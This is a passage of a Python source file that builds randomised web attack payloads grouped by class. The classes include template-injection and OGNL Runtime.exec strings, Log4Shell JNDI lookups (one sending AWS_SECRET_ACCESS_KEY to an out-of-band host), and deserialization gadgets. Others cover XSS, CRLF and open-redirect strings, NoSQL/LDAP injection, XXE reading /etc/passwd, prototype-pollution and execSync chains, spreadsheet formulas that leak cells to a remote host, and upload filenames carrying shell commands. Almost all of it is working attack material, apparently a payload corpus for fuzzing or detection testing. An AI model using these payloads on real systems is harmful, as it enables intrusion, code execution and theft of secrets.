    lambda r: f"*{{T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('{_cmd(r)}').getInputStream())}}",
    lambda r: f"${{@java.lang.Runtime@getRuntime().exec(\"{_cmd(r)}\")}}",
    lambda r: "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)}",
    lambda r: f"%{{(#_=\"multipart/form-data\").(#cmds=@java.lang.Runtime@getRuntime().exec(\"{_cmd(r)}\"))}}",
    lambda r: f"%{{(#a=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('{_cmd(r)}').getInputStream(),'utf-8'))}}",
]


def _jndi(r: random.Random) -> str:
    j = r.choice(["jndi", "${lower:j}ndi", "${::-j}${::-n}${::-d}${::-i}", "j${::-n}di", "${env:X:-j}ndi"])
    p = r.choice(["ldap", "rmi", "dns", "ldaps", "${lower:l}dap", "iiop"])
    return f"${{{j}:{p}://{_oast(r)}/{_tok(r, 5)}}}"


JNDI: list[Pattern] = [
    lambda r: _jndi(r),
    lambda r: f"{r.choice(['Mozilla/5.0 ', 'x-api-version: ', '', 'user='])}{_jndi(r)}",
    lambda r: f"${{${{::-$}}{{::-j}}ndi:ldap://{_oast(r)}/a}}",
    lambda r: f"${{jndi:ldap://{_oast(r)}/${{{r.choice(['sys:java.version', 'env:AWS_SECRET_ACCESS_KEY', 'hostName'])}}}}}",
]


def _b64(r: random.Random, n: int) -> str:
    return base64.b64encode(bytes(r.randrange(256) for _ in range(n))).decode()


SERIALIZED_PHP_JSON: list[Pattern] = [
    lambda r: f'O:{r.randint(4, 30)}:"{r.choice(["GuzzleHttp\\\\Psr7\\\\FnStream", "Monolog\\\\Handler\\\\SyslogUdpHandler", "stdClass", "PHPObjectInjection", "User"])}":{r.randint(1, 4)}:{{s:{r.randint(3, 9)}:"{_tok(r, 5)}";s:{r.randint(2, 9)}:"{r.choice(["system", "exec", "passthru"])}";}}',
    lambda r: f'a:{r.randint(1, 3)}:{{i:0;O:{r.randint(4, 30)}:"{_tok(r, 6)}":1:{{s:4:"exec";s:2:"id";}}}}',
    lambda r: f'unserialize(\'O:{r.randint(3, 12)}:"{r.choice(["User", "Test", "Gadget"])}":1:{{s:3:"cmd";s:{r.randint(2, 6)}:"whoami";}}\')',
    lambda r: f'{{"@type":"{r.choice(["com.sun.rowset.JdbcRowSetImpl", "org.apache.commons.configuration.JNDIConfiguration", "java.net.Inet4Address"])}","dataSourceName":"ldap://{_oast(r)}/a","autoCommit":true}}',
    lambda r: f"phar://{r.choice(['./uploads/', '/tmp/', ''])}{_tok(r, 6)}.{r.choice(['jpg', 'phar', 'gif'])}/{_tok(r, 3)}",
    lambda r: f'O:{r.randint(8, 28)}:"{r.choice(["Symfony\\\\Component\\\\Process\\\\Process", "Illuminate\\\\Broadcasting\\\\PendingBroadcast", "Doctrine\\\\Common\\\\Cache\\\\FilesystemCache"])}":{r.randint(1, 3)}:{{s:{r.randint(3, 8)}:"{_tok(r, 5)}";a:1:{{i:0;s:2:"id";}}}}',
    lambda r: f'C:{r.randint(8, 24)}:"{r.choice(["ArrayObject", "SplObjectStorage", "SplDoublyLinkedList"])}":{r.randint(10, 40)}:{{x:i:0;O:{r.randint(4, 12)}:"{_tok(r, 6)}":0:{{}}}}',
    lambda r: f'{{"__reduce__":["posix.system",["{r.choice(["id", "whoami"])}"]]}}',
    lambda r: f'pickle.loads(base64.b64decode("{_b64(r, 16)}"))',
]

_JAVA_B64_SAMPLES = (
    "XNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZZTaMLT7P4KxAwACSQAEc2l6ZUwACmNvbXBhcmF0b3J0",
    "XNyAC5qYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhw",
    "XNyABFqYXZhLmxhbmcuSW50ZWdlchLioKT3gYc4AgABSQAFdmFsdWV4cgAQamF2YS5sYW5nLk51bWJlcg==",
)
SERIALIZED_JAVA_B64: list[Pattern] = [
    lambda r: "rO0AB" + _b64(r, r.randint(24, 100)),
    lambda r: "rO0AB" + r.choice(_JAVA_B64_SAMPLES)[: r.randint(30, 72)],
    lambda r: "aced0005" + "".join(r.choice("0123456789abcdef") for _ in range(r.randint(40, 140))),
    lambda r: "aced0005737200" + "".join(r.choice("0123456789abcdef") for _ in range(r.randint(24, 96))),
    lambda r: "rO0ABXNyAB" + r.choice(["lvcmcuYXBhY2hlLmNvbW1vbnM=", "FqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZQ=="]) + _b64(r, r.randint(12, 36)),
    lambda r: f"ObjectInputStream.readObject({r.choice(['payload', 'body', 'stream'])})",
    lambda r: f"org.apache.commons.collections.functors.{r.choice(['InvokerTransformer', 'ChainedTransformer', 'InstantiateTransformer'])}",
]

SERIALIZED_DOTNET_YAML: list[Pattern] = [
    lambda r: "AAEAAAD/////" + _b64(r, r.randint(30, 120)),
    lambda r: "AAEAAAD/////AQAAAAAAAAA" + r.choice(["MAgAAAFFTeXN0ZW0=", "EQEAAAAgU3lzdGVt", "FAgAAAEZTaGFyZVBvaW50"]) + _b64(r, r.randint(8, 32)),
    lambda r: f'{{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start","ObjectInstance":{{"$type":"System.Diagnostics.Process, System"}}}}',
    lambda r: f"!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL [\"http://{_oast(r)}/\"]]]]",
    lambda r: f'<ObjectDataProvider MethodName="Start" ObjectType="System.Diagnostics.Process"><MethodParameters><string>cmd.exe</string><string>/c whoami</string></MethodParameters></ObjectDataProvider>',
    lambda r: f"BinaryFormatter {r.choice(['__VIEWSTATE', ' LosFormatter'])} AAEAAAD/////{_tok(r, 12)}",
]

XSS: list[Pattern] = [
    lambda r: f"{r.choice(['', chr(34) + '>', chr(39) + '>', '</script>', '--></', chr(34) + ' '])}<{r.choice(['svg', 'img src=x', 'body', 'details open', 'video src=x', 'iframe', 'input autofocus', 'math', 'marquee'])} {r.choice(['onload', 'onerror', 'onfocus', 'ontoggle', 'onmouseover', 'onanimationstart', 'onbegin'])}={r.choice(['alert', 'confirm', 'prompt', 'print'])}{r.choice(['(document.domain)', '(1)', '`1`', '(' + str(r.randint(1, 9999)) + ')'])}>",
    lambda r: f"{r.choice(['', chr(34) + '>', chr(39) + '>'])}<script>{r.choice(['alert', 'confirm', 'prompt'])}({r.choice(['document.domain', '1', '/xss/', 'document.cookie'])})</script>",
    lambda r: f"{r.choice([chr(34), chr(39)])} {r.choice(['onmouseover', 'onfocus', 'autofocus onfocus', 'onpointerenter'])}={r.choice(['alert', 'confirm'])}({r.choice(['document.domain', '1'])}){r.choice(['//', ' x=' + chr(34), ''])}",
    lambda r: f"javascript:{r.choice(['alert', 'confirm', 'eval'])}({r.choice(['document.domain', '1', 'atob(' + chr(39) + _b64(r, 9) + chr(39) + ')'])})",
    lambda r: f"<a href={r.choice(['javascript:alert(1)', 'jav&#x09;ascript:alert(1)', 'data:text/html;base64,' + _b64(r, 24)])}>{_tok(r, 4)}</a>",
    lambda r: f'<{r.choice(["iframe src", "embed src", "object data", "frame src"])}="{r.choice(["data:text/html;base64," + _b64(r, 24), "javascript:alert(" + str(r.randint(1, 99)) + ")", "data:image/svg+xml;base64," + _b64(r, 24)])}">',
    lambda r: f'<{r.choice(["form action", "button formaction", "base href", "a xlink:href", "area href"])}="{r.choice(["javascript:alert(1)", "data:text/html," + urllib.parse.quote("<script>alert(1)</script>"), "vbscript:msgbox(1)", "JaVaScRiPt:eval(name)"])}">{_tok(r, 4)}',
    lambda r: f'<meta http-equiv="refresh" content="0;url={r.choice(["javascript:alert(1)", "data:text/html;base64," + _b64(r, 24)])}">',
    lambda r: f"[{_tok(r, 4)}]({r.choice(['javascript:alert(1)', 'javascript:alert(document.cookie)', 'data:text/html;base64,' + _b64(r, 18)])})",
    lambda r: f'<svg><use href="{r.choice(["data:image/svg+xml;base64," + _b64(r, 24), "//" + _oast(r) + "/x.svg#a"])}"/></svg>',
    lambda r: f"{_tok(r, 5)}'-alert(document.domain)-'",
    lambda r: f"\\u003cscript\\u003ealert({r.randint(1, 999)})\\u003c/script\\u003e",
    lambda r: f'" {r.choice(["accesskey", "autofocus", "style", "class"])}={r.choice(["x", "1", "gfm"])} {r.choice(["onclick", "onfocus", "onmouseover"])}=alert(1)',
    lambda r: f'{_tok(r, 4)}"class="{r.choice(["gfm", "btn", "box"])}"a=\'{r.choice(["", "x"])}.png',
    lambda r: f'" autofocus onfocus=confirm({r.randint(1, 99)}) x="',
    lambda r: f"/{_tok(r, 6)}%2522{r.choice(['%80', '%FF', '%7F'])}%2520{r.choice(['accesskey', 'onclick', 'onmouseover'])}={r.choice(['x', 'alert(1)'])}",
    lambda r: f"/{_tok(r, 5)}\"{r.choice(['\x7f', ' '])}accesskey={r.choice(['x', 'a'])}",
    lambda r: f"<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=1 onerror=alert(1)&gt;\">",
    lambda r: f"<svg><animate onbegin=alert({r.randint(1,99)}) attributeName=x dur=1s></svg>",
    lambda r: f"${{alert({r.choice(['1', 'document.domain'])})}}",
    lambda r: f"<body onpageshow=alert({r.randint(1,99)})>",
    lambda r: f"<svg onload=alert({r.randint(1,99)})>",
    lambda r: f'" onmouseover=alert({r.randint(1,99)}) "',
    lambda r: f"<img src=x onerror=alert({r.randint(1,99)})>",
    lambda r: f"'-alert({r.randint(1,99)})-'",
    lambda r: f'"><script>alert({r.randint(1,99)})</script>',
    lambda r: f"'><img src=x onerror=alert({r.randint(1,99)})>",
    lambda r: f"</textarea><script>alert({r.randint(1,99)})</script>",
    lambda r: f"</title><svg onload=alert({r.randint(1,99)})>",
    lambda r: f"<svg/onload=alert({r.randint(1,99)})>",
    lambda r: f"<details/open/ontoggle=alert({r.randint(1,99)})>",
    lambda r: f"<marquee onstart=alert({r.randint(1,99)})>",
    lambda r: f"<marquee onstart={r.choice(['confirm', 'prompt', 'alert'])}({r.choice(['document.domain', 'window.name', str(r.randint(1, 99))])})>{_tok(r, 5)}</marquee>",
    lambda r: f"<video src=x onloadeddata={r.choice(['alert', 'confirm'])}(document.domain)></video>",
    lambda r: f"<audio src=x oncanplay={r.choice(['alert', 'prompt'])}({r.randint(1, 99)})></audio>",
    lambda r: f"<style>@keyframes {_tok(r, 2)}{{}}</style><{r.choice(['div', 'span', 'section'])} style=animation-name:{_tok(r, 2)} onanimationstart={r.choice(['alert', 'confirm'])}({r.randint(1, 99)})></{r.choice(['div', 'span', 'section'])}>",
    lambda r: f"{r.choice([chr(34)+'>', chr(39)+'>', ''])}<link rel={r.choice(['stylesheet', 'import', 'preload'])} href=//{_oast(r)}/{_tok(r, 5)}.css>",
    lambda r: f"{r.choice([chr(34)+'>', chr(39)+'>', ''])}<base href=//{_oast(r)}/{_tok(r, 4)}/>",
    lambda r: f"x onpointerrawupdate=import('//{_oast(r)}/{_tok(r, 3)}.js')",
    lambda r: f"<div popover id=p onbeforetoggle=alert({r.randint(1,99)})>",
    lambda r: f"<div style=content-visibility:auto oncontentvisibilityautostatechange=alert({r.randint(1,99)})>",
    lambda r: f"Function('return this')().{r.choice(['alert', 'confirm', 'prompt'])}({r.randint(1,99)})",
    lambda r: f"jav&#x09;ascript:alert({r.randint(1,99)})",
    lambda r: f"jav&#x0a;ascript:confirm(document.domain)",
]

CRLF_HEADER: list[Pattern] = [
    lambda r: f"{_tok(r, 4)}{r.choice(['%0d%0a', '%0a', '%0D%0A', chr(13) + chr(10), '%E5%98%8A%E5%98%8D'])}{r.choice(['Set-Cookie: ', 'Location: ', 'X-Injected: ', 'Content-Type: text/html', 'Content-Length: 0'])}{_tok(r, 6)}",
    lambda r: f"/%0d%0a{r.choice(['Set-Cookie:crlf=injection', 'Location:http://' + _oast(r)])}",
    lambda r: f"{_tok(r, 4)}%0d%0a%0d%0a<script>alert({r.randint(1, 99)})</script>",
    lambda r: f"{_tok(r, 5)}@{r.choice(['example.com', 'corp.org', 'domain.net'])}\r\n",
    lambda r: f"{_tok(r, 5)}@example.org\r\n{r.choice(['Bcc', 'Cc', 'Reply-To', 'X-Mailer'])}: {_tok(r, 4)}@evil.example",
    lambda r: f"{_tok(r, 5)}%0d%0aBcc:%20{_tok(r, 4)}@evil.example",
    lambda r: f"{_tok(r, 4)}\r\nSet-Cookie: {r.choice(['session', 'admin', 'auth'])}=1; Path=/",
    lambda r: f"{_tok(r, 4)}%E5%98%8A%E5%98%8DSet-Cookie:{_tok(r, 4)}=1",
    lambda r: f"{_tok(r, 4)}\r\n Location: https://{_oast(r)}",
    lambda r: f"https:{_oast(r)}/oauth/callback",
    lambda r: f"//{_oast(r)}/login",
    lambda r: f"/\\{_oast(r)}/{r.choice(['admin','login','callback'])}",
    lambda r: f"///{_oast(r)}/{_tok(r, 4)}",
    lambda r: f"\\\\{_oast(r)}\\{_tok(r, 4)}",
    lambda r: f"https://trusted.example.org@{_oast(r)}/{r.choice(['login', 'callback'])}",
    lambda r: f"%2f%2f{_oast(r)}/{r.choice(['login', 'admin'])}",
    lambda r: f"%5c%5c{_oast(r)}/{_tok(r, 4)}",
    lambda r: f"{_tok(r, 4)}%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK",
    lambda r: f"{_tok(r, 4)}\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
    lambda r: f"next=//{_oast(r)}/{r.choice(['login', 'home', 'cb'])}",
    lambda r: f"redirect=%2f%2f{_oast(r)}%2f{r.choice(['auth', 'ok'])}",
    lambda r: f"url=https:{_oast(r)}/{_tok(r, 4)}",
    lambda r: f"return=/\\{_oast(r)}/{_tok(r, 4)}",
    lambda r: f"{_tok(r, 4)}%0d%0aSet-Cookie:%20sid={_tok(r, 8)}",
    lambda r: f"%0d%0aSet-Cookie: a={r.randint(1,9)}",
    lambda r: f"%0d%0aLocation: https://{_oast(r)}",
    lambda r: f"//{_oast(r)}/a",
    lambda r: f"/\\{_oast(r)}/a",
    lambda r: f"https:{_oast(r)}/a",
    lambda r: f"{_tok(r, 4)}%250d%250aSet-Cookie:%20sid={_tok(r, 8)}",
    lambda r: f"{_tok(r, 4)}%0aLocation:%20https://{_oast(r)}",
    lambda r: f"{_tok(r, 4)}\u560d\u560aSet-Cookie: {_tok(r, 4)}=1",
]

NOSQL_LDAP_XPATH: list[Pattern] = [
    lambda r: f'{{"{r.choice(["username", "user", "email", "password", "login"])}":{{"${r.choice(["ne", "gt", "regex", "exists", "nin"])}":{r.choice(["null", "1", chr(34) + chr(34), chr(34) + ".*" + chr(34), "true", "[]"])}}}}}',
    lambda r: f"{r.choice(['username', 'password', 'user', 'login'])}[${r.choice(['ne', 'gt', 'regex', 'exists'])}]={r.choice(['x', '1', '.*', 'true'])}",
    lambda r: f'{{"$where":"{r.choice(["sleep(5000)", "this.password.match(/.*/)", "1==1"])}"}}',
    lambda r: f"*)({r.choice(['uid', 'cn', 'objectClass', 'mail'])}=*))(|({r.choice(['uid', 'cn'])}=*",
    lambda r: f"{_tok(r, 4)}' or '1'='1' or ''='",
    lambda r: f"' or count(/*)={r.randint(1, 9)} or 'a'='b",
    lambda r: f"admin)(&(password=*))",
    lambda r: f'"${r.choice(["ne", "gt", "gte", "regex", "exists", "nin", "where"])}": {r.choice(["null", "1", chr(34) + chr(34), "true", "[]", chr(34) + "^a" + chr(34)])}',
    lambda r: f'{{"$expr":{{"$function":{{"body":"function(){{{r.choice(["sleep(5000)", "return true", "return 1"])}}}","args":[],"lang":"js"}}}}}}',
    lambda r: f'{{"$or":[{{}},{{"{r.choice(["a", "user", "role"])}":"{_tok(r, 3)}"}}]}}',
    lambda r: f"{r.choice(['filter', 'q', 'where', 'query'])}[{r.choice(['user', 'password', 'role', 'email'])}][${r.choice(['ne', 'gt', 'regex', 'exists', 'nin'])}]={r.choice(['', '1', '.*', 'admin'])}",
    lambda r: f"{{\"query\":\"{{ __schema {{ types {{ name fields {{ name }} }} }} }}\"}}",
    lambda r: f"{_tok(r, 4)})(|(uid=*))",
    lambda r: f"' or string-length(//*[1])>{r.randint(1, 20)} or '1'='2",
    lambda r: f"' or substring(name(/*[1]),1,1)='{r.choice('abcdefghijklmnopqrstuvwxyz')}' or 'a'='b",
    lambda r: f'{{"query":"{{ __typename __schema {{ queryType {{ name }} }} }}"}}',
    lambda r: f'{{"email":{{"$ne":""}},"password":{{"$gt":""}}}}',
    lambda r: f"*)(objectClass=*))(&(objectClass=void",
    lambda r: f"' or '1'='1' or 'x'='x",
    lambda r: f'{{"$ne":""}}',
    lambda r: f"filter[$regex]=^{_tok(r, 3)}",
    lambda r: f"constructor.prototype.{r.choice(['isAdmin', 'shell', 'polluted'])}=true",
    lambda r: f'{{"constructor.prototype.{r.choice(["isAdmin", "polluted", "role"])}":true}}',
    lambda r: f'{{"account.__proto__.{r.choice(["admin", "role"])}":"{r.choice(["admin", "superuser"])}"}}',
    lambda r: f'{{"class.module.classLoader.DefaultAssertionStatus":true}}',
    lambda r: f'{{"{r.choice(["user", "pass", "token"])}":{{"$not":{{"$eq":""}}}}}}',
    lambda r: f'{{"{r.choice(["user", "pass", "email"])}":{{"$nin":[""]}}}}',
]

XXE: list[Pattern] = [
    lambda r: f'<?xml version="1.0"?><!DOCTYPE {_tok(r, 3)} [<!ENTITY {_tok(r, 3)} SYSTEM "{r.choice(["file:///etc/passwd", "http://" + _oast(r) + "/x", "file:///c:/windows/win.ini", "php://filter/convert.base64-encode/resource=index.php"])}">]>',
    lambda r: f'<!DOCTYPE x [<!ENTITY % {_tok(r, 3)} SYSTEM "http://{_oast(r)}/x.dtd"> %{_tok(r, 3)};]>',
    lambda r: f'<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" parse="text" href="file:///etc/passwd"/>',
    lambda r: f'<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:php="http://php.net/xsl"><xsl:value-of select="php:function(\'system\',\'id\')"/></xsl:stylesheet>',
    lambda r: f'<!DOCTYPE root [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;">]><root>&lol3;</root>',
    lambda r: f'<!DOCTYPE a SYSTEM "http://{_oast(r)}/evil.dtd"><a>&exfil;</a>',
    lambda r: f'<xsl:value-of select="document(\'http://{_oast(r)}/x\')"/>',
]

# Prototype pollution, RSC / Flight / framework gadget chains, Spring/OGNL/Jackson/Node
PROTO_RSC_GADGETS: list[Pattern] = [
    lambda r: f'{{"__proto__":{{"{r.choice(["polluted","isAdmin","shell","NODE_OPTIONS","status"])}":"{r.choice(["true","1","--require /tmp/x.js","/bin/sh"])}"}}}}',
    lambda r: f'{{"constructor":{{"prototype":{{"{r.choice(["env","execArgv","outputFunctionName","admin"])}":{r.choice(["true", chr(34)+"--eval=process.exit()"+chr(34), chr(34)+"x;process.mainModule.require('child_process').execSync('id')"+chr(34)])}}}}}}}',
    lambda r: f'{r.choice(["__proto__","constructor.prototype"])}[{r.choice(["shell","isAdmin","NODE_OPTIONS","cmd"])}]={r.choice(["/bin/sh","true","id","--inspect"])}',
    lambda r: f'{{"then":"$1:__proto__:then","status":"resolved_model","_response":{{"_prefix":"process.mainModule.require(\'child_process\').execSync(\'{_cmd(r)}\')"}}}}',
    lambda r: f'{{"_response":{{"_chunks":"$Q2","_formData":{{"get":"$1:constructor:constructor"}}}},"then":"$B0"}}',
    lambda r: f'class.module.classLoader.resources.context.parent.pipeline.first.pattern=%{{c2}}i%20if(%22j%22.equals(request.getParameter(%22pwd%22)))',
    lambda r: f'spring.cloud.function.routing-expression=T(java.lang.Runtime).getRuntime().exec("{_cmd(r)}")',
    lambda r: f'{{"@class":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://{_oast(r)}/obj","autoCommit":true}}',
    lambda r: f"process.mainModule.require('child_process').execSync('{_cmd(r)}')",
    lambda r: f"global.process.mainModule.constructor._load('child_process').exec('{_cmd(r)}')",
    lambda r: f'{{"status":"resolved_model","reason":-1,"_response":{{"_prefix":"var {r.choice(["a","x","fn"])}=arguments[\'\\\\x31\'];Promise.resolve({{}}).then({r.choice(["a","x","fn"])})"}}}}',
    lambda r: f'{{"_response":{{"_prefix":"var {r.choice(["r","c"])}=[].slice.call(arguments);Promise.resolve(process.mainModule.require(\'child_process\').execSync(\'{_cmd(r)}\'))"}},"then":"$1:__proto__:then"}}',
]

# Spreadsheet / CSV formula injection
CSV_FORMULA: list[Pattern] = [
    lambda r: f"=cmd|'/C {r.choice(['calc','whoami','powershell -c iwr http://' + _oast(r)])}'!A0",
    lambda r: f"+CMD|' /C {r.choice(['calc','whoami','cmd /c whoami'])}'!A{r.randint(0,9)}",
    lambda r: f"-cmd|'/c {r.choice(['notepad','whoami','ping ' + _oast(r)])}'!A0",
    lambda r: f"@SUM(1+1)*cmd|' /C {r.choice(['calc','whoami'])}'!A0",
    lambda r: f'=WEBSERVICE("http://{_oast(r)}/?d="&A{r.randint(1,9)})',
    lambda r: f'=HYPERLINK("http://{_oast(r)}/?leak="&A{r.randint(1,9)},"Click")',
    lambda r: f"=IMPORTXML(\"http://{_oast(r)}/x\",\"//a\")",
    lambda r: f'=DDE("cmd";"/C {r.choice(["calc","whoami"])}";"__xlb_A1")',
    lambda r: f"=1+1+cmd|'/C {r.choice(['calc', 'whoami'])}'!A0",
    lambda r: f'+IMPORTXML("http://{_oast(r)}/x","//a")',
    lambda r: f"-2+3+cmd|'/C {r.choice(['calc', 'powershell -c whoami'])}'!A0",
    lambda r: f'@WEBSERVICE("http://{_oast(r)}/?x="&A{r.randint(1,9)})',
    lambda r: f" =cmd|'/C {r.choice(['calc', 'whoami'])}'!A0",
    lambda r: f"\t=cmd|'/C {r.choice(['calc', 'whoami'])}'!A0",
    lambda r: f"\r=HYPERLINK(\"http://{_oast(r)}/x\",\"open\")",
]

# Malicious upload filenames / double extensions / path-bearing filenames
FILENAME_ATTACKS: list[Pattern] = [
    lambda r: f"{_tok(r,6)}.{r.choice(['php','phtml','phar','jsp','jspx','asp','aspx','ashx','cfc','py'])}{r.choice(['','.jpg','.png','%00.jpg',';.jpg','.txt'])}",
    lambda r: f"..%2f..%2fvar%2fwww%2fhtml%2f{_tok(r,5)}.{r.choice(['php','jsp','aspx'])}",
    lambda r: f"../../../etc/cron.d/{_tok(r,6)}",
    lambda r: f".htaccess",
    lambda r: f"{_tok(r,4)};{_cmd(r)}.jpg",
    lambda r: f"{_tok(r,4)}$({_cmd(r)}).png",
    lambda r: f"{_tok(r,5)}.svg",
    lambda r: f"{_tok(r,4)}\"{r.choice([';','|'])}{_cmd(r)}.pdf",
    lambda r: f"{_tok(r,5)}.php\x00.png",
    lambda r: f"..\\..\\windows\\system32\\{_tok(r,5)}.dll",
    lambda r: f"{_tok(r,4)}.asp;.jpg",
    lambda r: f"{_tok(r,4)}|whoami.csv",
    lambda r: f"{_tok(r,6)}.{r.choice(['php5','phtml','phar','shtml','cer','asa'])}{r.choice(['','.jpg','.png'])}",
    lambda r: f"{_tok(r,5)}.{r.choice(['aspx','ashx','jsp'])}::$DATA",
    lambda r: f"{_tok(r,4)}.{r.choice(['jsp','php'])};.{r.choice(['png','gif'])}",
    lambda r: f"{_tok(r,4)}.{r.choice(['php','phtml'])}%00.{r.choice(['gif','jpg'])}",
    lambda r: f"$({r.choice(['id','whoami'])}).{r.choice(['png','jpg','pdf'])}",
    lambda r: f"`{r.choice(['id','whoami'])}`.{r.choice(['jpg','png'])}",
    lambda r: f"{_tok(r,4)};{r.choice(['id','whoami'])};.pdf",
    lambda r: f"{_tok(r,4)}|cat /etc/passwd|.csv",
]

# Java JMX / Jolokia MBean probes
JAVA_MBEAN_GADGETS: list[Pattern] = [
    lambda r: f"java.lang:type={r.choice(['Runtime','Memory','OperatingSystem','ClassLoading'])}",
    lambda r: f"/jolokia/read/java.lang:type={r.choice(['Runtime','Memory','OperatingSystem'])}/{r.choice(['SystemProperties','Name','InputArguments'])}",
    lambda r: f"/actuator/jolokia/exec/java.lang:type=Memory/gc",
    lambda r: f"com.sun.management:type=HotSpotDiagnostic",
    lambda r: f"/jolokia/exec/com.sun.management:type=HotSpotDiagnostic/dumpHeap/!/tmp!/{_tok(r,5)}.hprof/true",
    lambda r: f"/api/jolokia/read/java.lang:type=Runtime",
    lambda r: f'{{"type":"EXEC","mbean":"com.sun.management:type=DiagnosticCommand","operation":"jvmtiAgentLoad","arguments":["/tmp/{_tok(r,5)}.so"]}}',
    lambda r: f'{{"type":"READ","mbean":"java.lang:type=Runtime","attribute":"SystemProperties"}}',
    lambda r: f"/jolokia/write/java.util.logging:type=Logging/LoggerLevel/root/ALL",
    lambda r: f"/actuator/env/{r.choice(['spring.datasource.password','aws.secretKey','logging.config'])}",
    lambda r: f"service:jmx:rmi:///jndi/rmi://{_oast(r)}:1099/jmxrmi",
]

ATTACK_GENERATORS: dict[str, list[Pattern]] = {
    "gen_java_mbean_gadgets": JAVA_MBEAN_GADGETS,
    "gen_proto_rsc_gadgets": PROTO_RSC_GADGETS,
    "gen_csv_formula": CSV_FORMULA,
    "gen_filename_attacks": FILENAME_ATTACKS,
    "gen_cmd_injection": CMD_INJECTION,
    "gen_arg_injection": ARG_INJECTION,
    "gen_windows_cmd": WINDOWS_CMD,
    "gen_server_page": SERVER_PAGE,
    "gen_sqli": SQLI,
    "gen_ssrf_oob": SSRF_OOB,
    "gen_path_traversal": PATH_TRAVERSAL,
    "gen_template_el": TEMPLATE_EL,
    "gen_jndi": JNDI,
    "gen_serialized_php_json": SERIALIZED_PHP_JSON,
    "gen_serialized_java_b64": SERIALIZED_JAVA_B64,
    "gen_serialized_dotnet_yaml": SERIALIZED_DOTNET_YAML,
    "gen_xss": XSS,
    "gen_crlf_header": CRLF_HEADER,
    "gen_nosql_ldap_xpath": NOSQL_LDAP_XPATH,
    "gen_xxe": XXE,
}
